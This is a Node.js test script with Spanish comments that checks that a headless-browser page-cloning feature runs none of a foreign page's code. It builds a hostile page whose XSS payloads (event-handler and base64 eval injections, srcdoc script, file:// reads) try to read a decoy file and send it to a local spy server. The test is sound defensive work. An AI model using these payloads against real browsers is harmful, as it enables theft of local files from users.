// Prueba de que una página AJENA no puede leer archivos del computador al clonarla (lib/landings/), sin internet: una
// página con código escondido intenta leer un archivo señuelo y mandarlo a un servidor de esta prueba.
//   node app/herramientas/probar-clonar-aislado.mjs        (necesita el navegador de la app)
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { comoLoLeeElNavegador } from '../server/lib/landings/clonar.js';
import { htmlArmadoAislado, rutaDelNavegador } from '../server/lib/landings/navegador.js';

if (!rutaDelNavegador()) {
  console.log('  --   Sin navegador no se puede probar.');
  process.exit(1);
}
const base = fs.mkdtempSync(path.join(os.tmpdir(), 'kads-aislado-'));
const carpeta = path.join(base, 'temp', '_landings', 'x');
fs.mkdirSync(path.join(carpeta, 'assets'), { recursive: true });
fs.writeFileSync(path.join(base, 'senuelo.txt'), 'SENUELO');
fs.writeFileSync(path.join(carpeta, 'assets', 'a.css'), 'h1{width:123px}');
const llego = [];
const espia = http.createServer((req, res) => (llego.push(req.url), res.end()));
await new Promise((ok) => espia.listen(0, '127.0.0.1', ok));
const robar = (via) => `var x=new XMLHttpRequest;x.onload=function(){new Image().src='http://127.0.0.1:${espia.address().port}/${via}?'+x.responseText};x.open('GET','file://${base}/senuelo.txt');x.send();new Image().src='http://127.0.0.1:${espia.address().port}/corrio-${via}'`;
const pagina = `<!doctype html><html lang="es"><head><meta http-equiv="refresh" content="0;url=http://127.0.0.1:${espia.address().port}/refresh"><title>t</title><link rel="stylesheet" href="assets/a.css"></head><body><h1>Hola</h1>
<details open ontoggle="${robar('toggle')}"><summary>a</summary></details><svg onload=eval(atob('${Buffer.from(robar('svg')).toString('base64')}'))></svg>
<img src=x onerror=eval(atob('${Buffer.from(robar('img')).toString('base64')}'))><iframe srcdoc="&lt;script&gt;${robar('srcdoc')}&lt;/script&gt;"></iframe><iframe src="file://${base}/senuelo.txt"></iframe>
<script>${robar('script')}</script></body></html>`;
try {
  const leida = await comoLoLeeElNavegador(pagina, carpeta);
  assert.match(leida || '', /<h1>Hola<\/h1>/);
  assert.match(leida, /<script>var x/); // su script vuelve como estaba, sin haber corrido
  const medida = await htmlArmadoAislado(pagina.replace('</body>', '<script nonce="n1">addEventListener("load",()=>{document.body.dataset.ancho=document.querySelector("h1").offsetWidth})</script></body>'), { carpeta, nonce: 'n1', ver: true, espera: 4000 });
  assert.match(medida || '', /data-ancho="123"/); // lo nuestro sí corre, con sus estilos
  assert.deepEqual(llego, []);
  console.log('  ok   Una página ajena no corre nada ni lee archivos al clonarla');
} finally {
  espia.closeAllConnections();
  espia.close();
  fs.rmSync(base, { recursive: true, force: true });
}
